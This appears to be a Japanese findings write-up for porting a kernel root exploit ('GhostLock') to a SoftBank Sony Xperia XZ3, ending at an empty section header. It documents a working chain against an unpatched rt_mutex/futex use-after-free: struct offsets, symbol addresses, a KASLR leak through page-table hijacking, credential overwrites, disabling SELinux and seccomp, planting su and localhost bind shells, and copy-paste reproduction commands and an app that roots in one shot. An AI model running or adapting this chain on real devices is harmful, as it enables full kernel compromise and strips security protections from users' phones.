# Xperia XZ3 (SoftBank 801SO) — GhostLock 4.9 移植 解析・検証結果

[English](FINDINGS.md) | [日本語](FINDINGS.ja.md)

最終更新: 2026-12-21
対象: `801SO` / build `52.1.D.0.382` / kernel `4.9.186-perf+` / aarch64
入力: `artifacts/boot/boot_X-FLASH-ALL-B6B5.sin`
(SHA-256 `5b7411e543bd3ffac87acca855020d9009ad5293876d25cbbc34ea0f5d67ed50`, 67,112,448 B)

**最終結果: 一時root + APatch/KernelPatch 統合 + Androidアプリ化に成功**
- 複数回の再起動でKASLRスライドの変化と一時root取得を確認
- アプリ（`com.ghostlock.xz3`）のワンショットで KASLRリーク → root →
  `kernelpatch.ko` ロード → `apd sepolicy --magisk --live` → `apd uid-listener` まで実行
- `/system/bin/kp -c id` → `uid=0(root) context=u:r:magisk:s0`
- 5回連続再起動テスト（各300秒滞在監視）で再起動なし（5/5合格）
- 再起動でroot/APatchは消え、KASLRスライドも変化する
- 使用バイナリ: `build/ghostlock64c`（32-bit compat userspace / 64-bit kernel offsets）

## 目次

1. [カーネル素性](#1-カーネル素性)
2. [CVE-2026-43499 の未パッチ確認](#2-cve-2026-43499-の未パッチ確認)
3. [カーネル構造体レイアウト](#3-カーネル構造体レイアウト)
4. [主要シンボル](#4-主要シンボルリンク時アドレス)
5. [実機チェック結果](#5-実機チェック結果)
6. [最終エクスプロイト設計](#6-最終エクスプロイト設計)
7. [実機検証ログ](#7-実機検証ログ成功例)
8. [再現コマンド](#8-再現コマンド)
9. [実装上の重要修正点](#9-実装上の重要修正点)
10. [実装・整備状況](#10-実装整備状況)
11. [ファイル構成](#11-ファイル構成)
12. [APatch / KernelPatch 4.9 統合](#12-apatch--kernelpatch-49-統合2026-12-21)
13. [安定性・再実行・アプリ堅牢化](#13-安定性再実行アプリ堅牢化2026-12-21)

---

## 1. カーネル素性

| 項目 | 値 |
|---|---|
| uname -r | `4.9.186-perf+` |
| uname -m | `aarch64` |
| /proc/version | `Linux version 4.9.186-perf+ (BuildUser@BuildHost) (gcc 4.9.x 20150123 (prerelease)) #1 SMP PREEMPT Mon Oct 5 21:20:47 2020` |
| SIN コンテナ | tar (`boot.cms` + `boot.000`) |
| bootimg | ANDROID! v1, page=4096, kernel=14,964,193 B, ramdisk=11,981,125 B |
| kernel | gzip展開後 Image 37,827,072 B |
| arm64 Image ヘッダ | text_offset=0x80000, image_size=0x2828000, flags=0xa |
| appended DTB | 3,188,760 B（Sony マルチDTB 11個連結） |
| リンクベース | `0xffffff8008080000` (`_text`) |
| `_stext` | `0xffffff8008081000` |
| kallsyms | 148,586 シンボル復元（`vmlinux-to-elf`） |

### マルチDTB（11個）
| # | size | model |
|---|---|---|
| 00 | 0x952ae | Sony Mobile Communications. **Akatsuki-SBM(SDM845 v2.1)** |
| 01 | 0x94161 | Sony Mobile Communications. **Akatsuki-SBM(SDM845 v1)** |
| 02 | 0x952f8 | Sony Mobile Communications. **Akatsuki-SBM(SDM845 v2)** |
| 03–09 | — | Qualcomm リファレンス (APQ8016/DB820c/MSM8996/SDM845 v1,v2,v2.1/MSM8916) |
| 10 | 0xad | 空 |

- 先頭3つが実機用。`compatible = "somc,akatsuki-sbm", "qcom,sdm845", "qcom,mtp"`
- `qcom,msm-id = 0x141 0x02 0x01` / `qcom,board-id = 0x08 0x00`
- `/memory/reg` はブートローダが実行時に書き込む方式で 0 埋め。
  reserved-memory の配置から DRAM ベースは `0x80000000` と判断。
- 実RAM 4GB 構成（`ramoops@ffc00000` が最大reserved）。

### 主要カーネル設定（`artifacts/kernel/kernel.config`）
- `CONFIG_THREAD_INFO_IN_TASK=y`
- `CONFIG_SLUB=y`, `CONFIG_SLUB_DEBUG` off, `CONFIG_SLAB_FREELIST_RANDOM` off
- `CONFIG_RT_MUTEXES=y`, `CONFIG_DEBUG_RT_MUTEXES` off
- `CONFIG_DEBUG_CREDENTIALS` off, `CONFIG_DEBUG_SPINLOCK` off
- `CONFIG_RANDOMIZE_BASE=y`, `CONFIG_DEBUG_RODATA=y`
- `CONFIG_ARM64_VA_BITS=39`, `CONFIG_ARM64_4K_PAGES=y`
- `CONFIG_ARM64_PAN=y`, `CONFIG_COMPAT=y`
- `CONFIG_ASHMEM=y`, `CONFIG_ION=y`, `CONFIG_CONFIGFS_FS=y`
- `CONFIG_USER_NS` off
- `CONFIG_KALLSYMS_ALL=y`, `CONFIG_IKCONFIG_PROC=y`
- `CONFIG_PANIC_ON_OOPS` off (`PANIC_ON_OOPS_VALUE=0`)

---

## 2. CVE-2026-43499 の未パッチ確認

`remove_waiter` @ `0xffffff800810b620`:

```asm
0xb644: mrs  x24, sp_el0            ; current
0xb648: add  x23, x24, #0x8f4       ; &current->pi_lock
0xb66c: str  xzr, [x24, #0x910]     ; current->pi_blocked_on = NULL
0xb718: mrs  x5, sp_el0             ; rt_mutex_adjust_prio_chain(..., current)
```

パッチ版は `waiter->task` を渡すが、本カーネルは `current` 前提。
→ **CVE-2026-43499 の primitive は未パッチで存在**（2020年ビルド）。

---

## 3. カーネル構造体レイアウト

### task_struct（逆アセンブルで確定）
| フィールド | offset | 根拠 |
|---|---|---|
| `state` | 0x50 | `show_state_filter` |
| `usage` | **0x60** | `rt_mutex_adjust_prio_chain` の atomic dec/inc (`add x2,x19,#0x60` → 0で `__put_task_struct`) |
| `prio` | 0xa0 | `rt_mutex_adjust_prio_chain`: `ldr w0,[x19,#0xa0]` |
| `static_prio` | 0xa4 | 連続配置 |
| `normal_prio` | 0xa8 | `rt_mutex_getprio` |
| `tasks` | 0x578 | `show_state_filter` の `container_of`、`init_task+0x578` の next/prev が有効ポインタ |
| `pid` 付近 | 0x5c8 | `commit_creds` の proc connector 経路 |
| `real_cred` / `cred` | 0x830 / 0x838 | `commit_creds` の `BUG_ON(task->cred != old)` |
| `comm` | 0x840 | `__get_task_comm` の `strncpy(..., task+0x840, ...)` |
| `signal` | 0x870 | `__put_task_struct` の sigcnt |
| `sighand` | 0x878 | `do_send_sig_info`（siglock = sighand+0x808） |
| `pi_lock` | 0x8f4 | `task_blocks_on_rt_mutex` / `rt_mutex_adjust_pi` |
| `pi_waiters` (rb_root) | 0x900 | `rt_mutex_getprio` / `rt_mutex_enqueue_pi` |
| `pi_waiters_leftmost` | 0x908 | 同上 |
| `pi_blocked_on` | 0x910 | `task_blocks_on_rt_mutex` / `rt_mutex_adjust_pi` |

補助確認: `init_sighand = init_task+0xf00`、`init_signals = init_task+0x1728`
→ `sizeof(struct task_struct) = 0xf00`

> 注: 初期解析メモにあった `usage = 0x614` は誤り。`CONFIG_THREAD_INFO_IN_TASK=y`
> のため `task_struct` 先頭に `thread_info` が埋め込まれ、`usage` は `+0x60`。
> 実機では `+0x60` にシードしないと `__put_task_struct(偽タスク)` でクラッシュした。

### struct cred
`prepare_kernel_cred` で `memcpy(new, old, 0xa8)` → **sizeof(cred) = 0xa8**
- `usage` 0x00 / `uid` 0x04 / `gid` 0x08 / `suid` 0x0c / `sgid` 0x10 / `euid` 0x14 / `egid` 0x18 / `fsuid` 0x1c / `fsgid` 0x20 / `securebits` 0x24
- `cap_inheritable` 0x28 / `cap_permitted` 0x30 / `cap_effective` 0x38 / `cap_bset` 0x40 / `cap_ambient` 0x48
- `CONFIG_DEBUG_CREDENTIALS` off のためエンジンの `CRED_UID_OFF=0x04` / `CRED_CAPS_OFF=0x28` がそのまま使える

### struct rt_mutex（gl_arch.h の arm64 定数と一致）
| フィールド | offset |
|---|---|
| `wait_lock` | 0x00 |
| `waiters` (rb_root) | 0x08 |
| `leftmost` | 0x10 |
| `owner` | 0x18 |

### struct rt_mutex_waiter（gl_arch.h の arm64 定数と一致）
| フィールド | offset |
|---|---|
| `tree_entry` (rb_node) | 0x00 (parent_color), 0x08 (right), 0x10 (left) |
| `pi_tree_entry` (rb_node) | 0x18, 0x20, 0x28 |
| `task` | 0x30 |
| `lock` | 0x38 |
| `prio` | 0x40 |
| `deadline` | 0x48 |
| **size** | **0x50** |

> 注: `CONFIG_DEBUG_RT_MUTEXES` は off。`+0x48` は `ww_ctx` ではなく `deadline`
> （`rt_mutex_adjust_prio_chain` が `task+0x4c8` から `waiter+0x48` へ書く）。
> エンジンの `RTW_SIZE=0x48` は `deadline` をスタンプしないが、`rt_mutex_enqueue`
> 前にカーネルが上書きするため動作上は問題ない。

### futex_wait_requeue_pi のスタック配置（重要）
`futex_wait_requeue_pi.constprop.17` @ `0xffffff800813b0f8`:
- frame: `0x1a0`
- `futex_q q`: `x29+0x128`
- **`rt_mutex_waiter rt_waiter`: `x29+0xd8`**（サイズ 0x50）
- `hrtimer_sleeper`: `x29+0x90`
- `key2`: `x29+0x78`

32-bit compatプロセスのfutex syscall経路:
- `compat_sys_futex` frame `0x90` → `do_futex` frame `0x140` → `futex_wait_requeue_pi` frame `0x1a0`
- `x29 = S - 0x90 - 0x140 - 0x1a0 = S - 0x370`
- waiter = `x29 + 0xd8 = S - 0x298`（範囲 `S-0x298 .. S-0x248`）

---

## 4. 主要シンボル（リンク時アドレス）

| シンボル | アドレス |
|---|---|
| `init_task` | `0xffffff800a221900` |
| `init_cred` | `0xffffff800a22fcd0` |
| `selinux_enforcing` | `0xffffff800a491000` |
| `commit_creds` | `0xffffff80080c8a34` |
| `prepare_kernel_cred` | `0xffffff80080c8fb8` |
| `kallsyms_lookup_name` | `0xffffff8008145108` |
| `ashmem_fops` | `0xffffff80093311f8` |
| `ashmem_fops.unlocked_ioctl` | `0xffffff8009331240` (`ashmem_ioctl`) |
| `ashmem_fops.compat_ioctl` | `0xffffff8009331248` (`compat_ashmem_ioctl`) |
| `ashmem_misc` | `0xffffff800a337228` |
| `ashmem_misc.fops` | `0xffffff800a337238` |
| `ashmem_open` | `0xffffff8008b52678` |
| `ashmem_release` | `0xffffff8008b52518` |
| `ashmem_ioctl` | `0xffffff8008b52d00` |
| `ashmem_mmap` | `0xffffff8008b526fc` |
| `configfs_read_file` | `0xffffff8008280854` |
| `configfs_write_file` | `0xffffff8008280c54` |
| `remove_waiter` | `0xffffff800810b620` |
| `rt_mutex_adjust_prio_chain` | `0xffffff800810b080` |
| `rt_mutex_adjust_pi` | `0xffffff800810b814` |
| `rt_mutex_wait_proxy_lock` | `0xffffff800810b9d4` |
| `rt_mutex_start_proxy_lock` | `0xffffff800810b908` |
| `rt_mutex_cleanup_proxy_lock` | `0xffffff800810ba5c` |
| `compat_sys_setsockopt` | `0xffffff8008e41d90` |
| `compat_ip_setsockopt` | `0xffffff8008e9648c` |
| `compat_mc_setsockopt` | `0xffffff8008e40508` |
| `ip_setsockopt` | `0xffffff8008e9640c` |
| `do_ip_setsockopt.isra.13` | `0xffffff8008e9563c` |

シンボル一覧: `artifacts/kernel/kallsyms.json`（148,586件）

---

## 5. 実機チェック結果

| 項目 | 結果 |
|---|---|
| `ro.product.device` | `801SO` |
| fingerprint | `Sony/801SO/801SO:10/52.1.D.0.382/052001D000038200726438165:user/release-keys` |
| incremental | `052001D000038200726438165` |
| CPUコア数 | 8 |
| Seccomp (shell) | 0 |
| `/dev/ashmem` | 存在 (0666) |
| `/dev/ion` | 存在 (0644 root:system) |
| `/sys/kernel/config` | 未マウント（空、mkdir不可） |
| `perf_event_paranoid` | **3**（perf不可） |
| `kptr_restrict`/`dmesg`/`iomem`/`kallsyms`/device-tree | 権限拒否 |
| SELinux | 起動時Enforcing（セットアップ中は一時的にPermissive、APatchセットアップ後にEnforcingへ復帰） |
| CTR_EL0 | `0x84448004`（DminLine=4 → 64Bキャッシュライン） |
| pagemap PFN | 0（非公開） |

### mm_struct キャッシュ
- `mm_alloc` が `memset(mm, 0, 0x350)` → `sizeof(mm_struct)=0x350`
- `kmem_cache_create("mm_struct", 0x350, 0, 0x04042000, NULL)`
  （`SLAB_HWCACHE_ALIGN|SLAB_PANIC|SLAB_ACCOUNT`）
- HWCACHE_ALIGN(64B) → object size `ALIGN(0x350,0x40)=0x380`
- `SLUB`, `SLUB_DEBUG` off, `nr_cpu_ids=8`, `slub_max_order=3`
  → `min_objects=4*(fls(8)+1)=20` → **order 3 (32KB), 36 objects**
- プロファイル: `mm_obj_size=0x380`, `mm_slab_shift=15`, `mm_objs=36`

### 線形マップ（direct map）のランダム化
- `CONFIG_RANDOMIZE_BASE=y` により `memstart_offset_seed` でDRAM配置が
  `PAGE_OFFSET + k*1GB` だけずれる（最大256GB）。
- 実測のmm/task構造体は `0xffffffd4...`〜`0xfffffff...` に出現。
- mm探索窓は `0x3f00000000`（252GB）に拡大して対応。
- `heap_ptr()` も dmap モードでは `0xffffffff00000000` 未満まで許可する必要がある。

---

## 6. 最終エクスプロイト設計

### 6.1 使用バイナリ
`build/ghostlock64c`:
- 32-bit ARM userspace（`armv7a-linux-androideabi28`, static）
- `-DGL_ARCH_ARM64` でカーネル構造体は64-bit前提
- `STAMP_COMPAT=1`（264→260バイトの4バイトgap除去）

### 6.2 スタンプ（UAF書き込み）経路
`rt_mutex_adjust_prio_chain` を起動するため、waiterスレッドのカーネルスタック上の
stale waiterを `setsockopt` のカーネルスタックコピーで上書きする。

**IPv4 TCP (`method 2`) の compat 経路:**

```text
compat_sys_setsockopt              frame 0x70
└─ compat_sock_common_setsockopt   frame 0x10
   └─ compat_tcp_setsockopt        frame 0x10
      └─ inet_csk_compat_setsockopt frame 0x10
         └─ compat_ip_setsockopt    frame 0x30
            └─ compat_mc_setsockopt frame 0x80
               └─ ip_setsockopt     frame 0x40
                  └─ do_ip_setsockopt frame 0x1a0, buffer = x29+0x90 = entry-0x110
```

合計 `D = 0x70+0x10+0x10+0x10+0x30+0x80+0x40+0x110 = 0x2a0`。
カーネルバッファ先頭は `S-0x2a0`、waiterは `S-0x298` → **buffer offset 8**。

- IPv4 UDP (`method 0`) は `D=0x290` で8バイト不足
- IPv6 dgram (`method 4`) は `D=0x280` でさらに不足
- `STAMP_COMPAT` により、compat `group_source_req` の4バイトgapを除去した
  260バイト入力から、カーネル側で264バイトの64-bitレイアウトが再構成される
- 最終設定: `stamp_method=2`, `stamp_offset=8` をXZ3プロファイルに焼き込み済み
  （環境変数 `GHOSTLOCK_STAMP_METHOD` / `GHOSTLOCK_STAMP_OFFSET` はデバッグ用上書きとして残す）

### 6.3 偽オブジェクトと書き込みプリミティブ
制御ページ（32KB slab page）の内容:
- `0x010`: L1 block descriptor `0x80000F51`（VA `0x80000000` → phys `0x80000000`、1GB、normal WB）
- `0x100`: fake `rt_mutex`（`wait_lock=0`, `waiters=0x140`, `leftmost=0x140`, `owner=0`）
- `0x140`: fake waiter（`parent_color=1`, `task=PI_TASK`, `lock=page+0x100`, `prio=0`）
- `0x200`: fake fops
- `0x400`: fake task（usageは `task_usage_off=0x60` にシード）

stale waiterのpayload:
- `parent_color = value`（書き込みたい値）
- `rb_right = 0`
- `rb_left = target`（書き込み先）
- `task = PI_TASK`（`init_task`）
- `lock = g_fake_lock`
- `prio = 0x7fffffff`

`rb_erase` の左子のみケースで以下が実行される:
```text
*(rb_left) = parent_color    // target に value を書き込む
parent->rb_right = rb_left   // page_base+8 に target（witness）
```

**owner=0 が重要**: 本カーネルでは偽タスクを `rt_mutex.owner` にすると
`rt_mutex_adjust_prio_chain` のowner処理経路でクラッシュした。
`owner=0` にするとdequeue/enqueue（任意書き込み）後に安全に終了する。
→ プロファイルの `exploit.lock_no_owner=1` で既定化（環境変数 `GHOSTLOCK_LOCK_NOOWNER` も上書き可）

### 6.4 KASLRスライド取得（pgd hijack方式）
direct-map aliasで `random_table[boot_id].data` を書き換える方式は、
線形マップのランダム化により事前アドレス計算が困難なため不採用。

最終手順:
1. `prepare_reclaimed_page()` で mm_struct slab を解放・再確保し、
   制御ページ `page_base` を得る
2. ライブ子プロセス B を fork し、futexハッシュ衝突タイミングで
   `B->mm` をリーク（252GB窓）
3. B を ptrace stop → CONT し、満杯のpipeへの `write(dp[1], 0x81331240, 8)` で
   カーネル内にブロックさせる
4. `target = B_mm + 0x48`（`mm->pgd`）、`parent_color = page_base` として
   stampを実行 → `*(B_mm+0x48) = page_base` により B のPGDを制御ページへ差し替え
5. 親がpipeをdrainすると B の `copy_from_user(0x81331240)` が偽PGDを引き、
   phys `0x81331240`（= `ashmem_fops+0x48` = `ashmem_ioctl` の実行時ポインタ）を読む
6. B はリーク後も大きめの `write()`（pipe容量超）でカーネル内にブロックさせ続け、
   偽PGDのままユーザ空間へ戻って `exit_mmap()` を走らせないようにする
7. 親がpipeから先頭8バイトを読み取り、
   `slide = leaked - 0xffffff8008b52d00` を計算

### 6.4.1 ワンショット実行
`--kbase --no-shell` のように `--leak-only` を付けない場合:
1. 親プロセスがKASLRステージ専用の子プロセスをfork
2. 子が `run_kbase_stage()` を実行し、スライドをパイプで親へ返す
3. 子はスレッド・Bを保持したまま待機（標準出力/エラーは `/dev/null` へ切り離し）
4. 親は `execv("/proc/self/exe", ["--slide", slide, ...])` で自分自身を再実行
5. 新しいプロセスイメージでrootステージを実行

これによりKASLRステージのスレッド/futex状態や子プロセスがrootステージへ持ち越されない。

物理アドレス対応:
- `image_base` link `0xffffff8008080000` → phys `0x80080000`
- `ashmem_fops+0x48` link `0xffffff8009331240` → phys `0x81331240`

### 6.5 フルroot
1. 取得したスライドでプロファイルの全アドレスを再配置
2. 同じstampプリミティブで `ASHMEM_MISC_FOPS`（`ashmem_misc+0x10`）を
   `g_fake_fops` に上書き
3. `/dev/ashmem` をopenし、fake fopsの `configfs_read_file` / `configfs_write_file`
   経由でカーネルread/writeを確立
4. fake fopsの未使用スロット（`0x50` compat_ioctl, `0x08` llseek）を実値に修復
5. `init_task.comm == "swapper"` と `init_task.tasks` の整合性を検証
6. task listを `comm` で走査して自タスクを特定（`heap_ptr` はdmap全域許可）
7. `cred` の uid/gid/caps を0/fullに書き換え、`selinux_enforcing=0`
8. rootデーモンをforkして保持。`/sbin/su` を設置し、bind shellを起動

---

## 7. 実機検証ログ（成功例）

```text
[*] using forced kaslr slide 0x4200000
[*] stamp method 2 of 7, ipv4 stream, level 0, proven
[+] child mm 0xffffffd500388700, addr-first 4-word key, hashsize 2048
[+] controlled page ...
[*] requeue returned -1, errno 110
[*] probe 0, waiter at 8 of 264, prio 139
[*] probe 0 survived, witness 29
[+] fops overwritten, stamp offset 8
[+] kernel read and write live
[*] fops slot 0x50 restored to 0xffffff800cd53260
[*] fops slot 0x8 restored to 0xffffff800cd52b28
[+] uid 0 with all capabilities
[*] write 0 to 0xffffff800e691000
[+] selinux permissive
[+] su at /sbin/su
[+] root ready, daemon pid 7065
```

確認:
```text
$ adb shell /sbin/su -c id
uid=0(root) gid=0(root) groups=0(root),1004(input),1007(log),...
```

rootデーモン稼働中:
- `/sbin/su -> /data/local/tmp/su`
- bind shell: `127.0.0.1:9999`
- raw shell: `127.0.0.1:9060`

> `pm disable com.amazon...` はXZ3向けパッケージではないため未適用（0/2）だが、
> root取得・動作には影響しない。

---

## 8. 再現コマンド

```bash
make NDK=$HOME/.cache/android-ndk/android-ndk-r27d compat
adb push build/ghostlock64c /data/local/tmp/ghostlock64c
adb shell chmod 755 /data/local/tmp/ghostlock64c
```

### ワンショットroot（環境変数不要・推奨）
```bash
adb shell "timeout -s KILL 130 /data/local/tmp/ghostlock64c --kbase --no-shell"
```

成功時の確認:
```bash
adb shell /sbin/su -c id
# uid=0(root) ...
```

### APatch / KernelPatch 統合ワンショット（CLI）
```bash
adb push app/assets/kernelpatch.ko /data/local/tmp/kernelpatch.ko
adb push app/assets/apd /data/local/tmp/apd
adb push app/assets/busybox /data/local/tmp/busybox
adb shell "timeout -s KILL 155 /data/local/tmp/ghostlock64c --kbase --apatch --no-shell"
# 確認
adb shell /system/bin/kp -c "id; cat /proc/self/attr/current"
# uid=0(root) ... context=u:r:magisk:s0
```

アプリからの実行・ビルド手順は [`../app/README.ja.md`](../app/README.ja.md) を参照。

### KASLRスライドのみ取得（任意）
```bash
adb shell "timeout -s KILL 105 /data/local/tmp/ghostlock64c --kbase --leak-only"
```

### 取得済みスライドでroot取得（任意）
```bash
adb shell "timeout -s KILL 115 /data/local/tmp/ghostlock64c --slide <スライド> --no-shell"
```

### 注意
- 再起動でrootは消え、KASLRスライドも変わる
- ワンショットのKASLR子プロセスとリーク用子プロセスBは、再起動まで待機したまま残る
- ホスト側 `timeout` で `ssh` を切ると端末側プロセスが残るので、端末側の `timeout -s KILL` を使う

---

## 9. 実装上の重要修正点

| 項目 | 内容 |
|---|---|
| `task_usage_off` | `0x60`（`CONFIG_THREAD_INFO_IN_TASK=y`）。プロファイルに追加 |
| `lock_no_owner`（profile） | fake rt_mutex の `owner=0`。owner処理経路のクラッシュ回避 |
| `heap_ptr()` dmap拡張 | `g_dmap_mode` 時は `0xffffffff00000000` 未満まで許可 |
| `STAMP_COMPAT` | 32-bit compat入力260B → カーネル264Bレイアウト再構成 |
| stamp_method=2 / stamp_offset=8 | IPv4 TCP経路のスタック深さ `0x2a0` に合わせ、プロファイルに焼き込み |
| ワンショットexec | KASLR子プロセス＋`execv("/proc/self/exe")`でクリーンなrootステージへ |
| リーク子Bの抑留 | pipe容量超のwriteでカーネル内にブロックさせ、偽PGDでのexit_mmapを防止 |
| mm探索窓 252GB | `memstart_offset_seed` による線形マップずれ対応 |
| `--kbase` / `--slide` | 外部スライド注入とpgd hijackステージ |

以前のデバッグ用環境変数（`GHOSTLOCK_STAMP_*`, `GHOSTLOCK_STATE`,
`GHOSTLOCK_LOCK_NOOWNER`, `GHOSTLOCK_MM`, `GHOSTLOCK_PGD_TEST`,
`GHOSTLOCK_PGD_NOTRIGGER`）は最終パッケージから削除した。
残しているのは内部用の `GHOSTLOCK_KBASE_CHILD` と、アプリが使う
`GHOSTLOCK_KPATCH` / `GHOSTLOCK_APD` / `GHOSTLOCK_BUSYBOX` のみ。

---

## 10. 実装・整備状況

1. GhostLockアプリ用プロファイル・配布スクリプトへの統合（完了）
2. 診断用環境変数・診断コードの通常経路からの分離（完了）
3. ワンショット実行の安定性向上（実装・連続実機検証まで完了）
4. APatch / KernelPatch 4.9 統合（完了）
5. アプリUI（MD2 Dark）・自動リトライ・再実行冪等性（完了）
6. 統合ビルドスクリプト（`app/build-all.ps1`）とKernelPatch差分の同梱（完了）

---

## 11. ファイル構成

```text
.
├── src/                          # GhostLock 4.9 エンジン本体
│   └── devices/akatsuki.h        # XZ3プロファイル
├── app/                          # Androidアプリ / ビルドスクリプト / assets
│   ├── build-all.ps1             # 統合ビルド
│   ├── build-native.sh           # libghostlock.so ビルド
│   ├── build-kernelpatch.sh      # kernelpatch.ko ビルド
│   ├── fetch-apatch.ps1          # APatch取得
│   ├── kernelpatch/              # KernelPatch 4.9差分・compat・config
│   ├── res/                      # MD2 Dark リソース
│   └── src/com/ghostlock/xz3/    # MainActivity / UIクラス
├── xz3/
│   ├── README.md
│   ├── FINDINGS.md
│   ├── stability-test.sh
│   ├── tools/                    # 解析・検証用ソース
│   └── artifacts/                # 大きい解析用ファイル（gitignore）
│       ├── boot/
│       └── kernel/
└── THIRD_PARTY_NOTICES.md
```

`artifacts/` はGit管理外。`boot_X-FLASH-ALL-B6B5.sin` から再生成可能。


---

## 12. APatch / KernelPatch 4.9 統合（2026-12-21）

### カーネルソースとモジュールビルド
- `sjllls/android_kernel_sony_sdm845` の `stock-import` ブランチ = **4.9.186**
- XZ3のIKCONFIG `.config` を適用し、`task_struct` / `cred` の
  コンパイル時オフセット検証がすべて一致
- 最小 `hello.ko` の insmod に成功（vermagic `4.9.186-perf+ SMP preempt mod_unload modversions aarch64`）
- KernelPatch `0.13.9` (`d4c88d6`) + OPPO 4.9互換パッチを適用して `kernelpatch.ko` をビルド
- OPPO固有の `gd6.ko` / `gd4.ko` はXZ3では不要

### 4.9向け修正
- OPPOパッチの `CONFIG_CONSTRUCTORS` / `CONFIG_FTRACE_MCOUNT_RECORD` 強制を外し、
  XZ3実機configの `struct module` レイアウト（0x380 / exit@0x300）に一致させた
- `sys_call_table` が読み取り専用のため `probe_kernel_write` が `-EFAULT`。
  `__set_fixmap`（kallsyms解決）と `kimage_voffset` を使うfixmap書き込みに変更

### 統合ワンショット
`ghostlock64c --kbase --apatch --no-shell`:
1. KASLRリーク（隔離子プロセス）→ `execv` で自分自身を `--slide` 付き再実行
2. フルroot取得
3. `/data/local/tmp/kernelpatch.ko` を `finit_module`
4. `/data/local/tmp/apd` を `/data/adb/apd` に配置
5. `/data/adb/apd sepolicy --magisk --live`
6. `/data/adb/apd uid-listener` 起動

### アプリプロセス（Seccomp=2 / untrusted_app）対応
- `/dev/ashmem` がSELinuxで拒否されるため、制御ページの独立した偽lock/waiter 4組を使い、
  UAF書き込み4回で `selinux_enforcing` の4バイトを1バイトずつ0にする
- その後 `/dev/ashmem` をopenしてカーネルR/Wを確立
- `task_struct->seccomp` (+0x8d8) と TIF_SECCOMP (bit 11) をクリアして `finit_module` を可能にする

### 実機検証
- アプリ（`com.ghostlock.xz3`）からワンショット実行に成功（exit=0）
- `/system/bin/kp -c id` → `uid=0(root) gid=0(root) context=u:r:magisk:s0`
- APatch Manager (`me.bmax.apatch`) は trusted manager として認識
- 初期テストではアプリ実行から数分で1回再起動を観測。LMK/OOMによるKASLR用子プロセス終了→
  fake PGDの `exit_mmap` が原因と判断し、以下を実装：
  - KASLR子プロセス/B/apd listenerの `oom_score_adj=-1000`
  - APatch成功時に `ashmem_misc.fops` を実FSの `ashmem_fops` に復元してGhostLockデーモンを残さない
  - mm_structリークのプローブ数を32768に増加、広域ブルートフォースの長時間ハングを削除
- 修正版ではアプリ実行後5分以上再起動せず安定（`oom_score_adj=-1000`を確認）


---

## 13. 安定性・再実行・アプリ堅牢化（2026-12-21）

### 実装
- **自動リトライ**: ヘルパー側のkbaseステージを最大3回リトライ。
  PGD上書き前に失敗した場合のみ停止中のlive childを安全に回収する。
  アプリ側も `exit=2`（kbase失敗）時に最大2回まで再試行する。
- **再実行の冪等性**: `kernelpatch` がロード済みなら `finit_module` をスキップ。
  `/proc/*/cmdline` から既存の `/data/adb/apd uid-listener` を検出して重複起動を防止し、
  既存プロセスの `oom_score_adj=-1000` を再適用。`/system/bin/kp` の生成を待機。
- **アプリUX**: 試行回数・最終結果をステータス表示。実行中は `PARTIAL_WAKE_LOCK` と
  `FLAG_KEEP_SCREEN_ON` を保持。二重起動防止、成功/失敗トースト。
- **デバッグ整理**: 診断用環境変数を削除し、未使用関数を除去してビルド警告ゼロ。
- **フォールバック**: APatch失敗時も `ashmem_misc.fops` を復元して `exit=7`。
  復元失敗時のみGhostLockデーモン保持へフォールバック。
- **連続テスト**: `xz3/stability-test.sh` を追加（再起動→ワンショット→検証→滞在監視を複数回）。

### 実機検証（ステージ1完了）
- APatch失敗フォールバック（`GHOSTLOCK_KPATCH=/nonexistent`）: APatch失敗、fops復元、デーモンなし、再起動なし
- 再起動なしの2回連続ワンショット（冪等性）: 2回目は `kernelpatch already loaded` /
  `uid-listener already running pid 20852` を検出して `exit=0`
- 自動リトライ: kbase attempt 1 のmmリーク失敗後、attempt 2で成功する実例を確認
- 画面OFF/スリープ遷移中の実行: `exit=0`
- 追加安定化:
  - kbase child/Bをroot credential化し、全スレッドをアプリcgroupからroot cgroupへ移動
    （`am force-stop com.ghostlock.xz3` 後もkbase/B/apdが生存することを確認）
  - `root_listener` / shell listenerに `SOCK_CLOEXEC`、apd起動前のfdクローズを追加
    （apdが抽象Unixソケットを継承して2回目が `EADDRINUSE` になる問題を解消）
  - `onNewIntent` で既存Activityへのautorun Intentに対応

### SELinux Enforcing復帰（2026-12-22）
- `apd sepolicy --magisk --live` 後に `apd uid-listener` を `u:r:magisk:s0` で起動
  （`/proc/self/attr/current` へ書き込み）。sync pipeでcontext遷移と `execv` 完了を待ってから
  親がEnforcingへ戻す
- `ashmem_misc.fops` 復元後、カーネルR/Wで `selinux_enforcing` に1を書き込み読み戻し。
  失敗時はPermissiveのまま警告ログ
- クリーンなEnforcing起動から実機検証：
  - ワンショット `exit=0`、ログに `apatch: uid-listener context u:r:magisk:s0` /
    `selinux enforcing restored`
  - `getenforce` → `Enforcing`
  - `/system/bin/kp -c "id; cat /proc/self/attr/current"` → `uid=0(root)` / `u:r:magisk:s0`
  - `apd` context → `u:r:magisk:s0`、APatchモジュール一覧取得可
  - APatch ManagerのrootプロセスがEnforcing下で正常終了（`System.exit status: 0`）
  - Enforcing下で2回目ワンショットを実行し、UAFで一時Permissive化→既存listener再利用→
    Enforcing復帰まで成功（`exit=0`）
- `--apatch` を使わないGhostLock rootデーモン経路は従来どおりPermissiveのまま

### ソフトリブート安定化：偽PGD子プロセスのsetsid分離（2026-12-22）
- 症状：APatch Managerの「Soft reboot」（`/data/adb/apd soft-reboot`、frameworkの `stop`/`start`）で
  `kswapd0` が `page_lock_anon_vma_read` / `down_read_trylock` で破損した `anon_vma->root` を踏み、
  カーネルパニック→再起動した。
- 原因：one-shotのkbase子プロセスと固定子プロセスBがアプリのヘルパーからforkされ、アプリの
  セッション/プロセスグループを継承していた。framework停止時に両者がkillされ、偽PGD
  （`mm->pgd = page_base`）のままのBが `exit_mmap()` で偽PGDのスラブページを解放し、
  後でanon_vma/rmap経路に再利用されて破壊した。
- 修正：one-shotのkbase子プロセス（`run_kbase_stage()` 前）と子プロセスB（`write()` でブロックする前）で
  `setsid()` を呼び、アプリのセッション/プロセスグループから分離。
- 実機検証：one-shot後、`/proc/<kbase>/stat` と `/proc/<B>/stat` が独自のsession/pgrpを持つことを確認。
  2回連続の `/data/adb/apd soft-reboot` でuptimeが継続し、`getenforce` はEnforcing、
  `kp -c id` は `uid=0`/`u:r:magisk:s0`、kbase子プロセス/B/apdが生存し、kswapdパニックなし。

### init_cred差し替え＋usage pin（Sesame着想、2026-12-24）
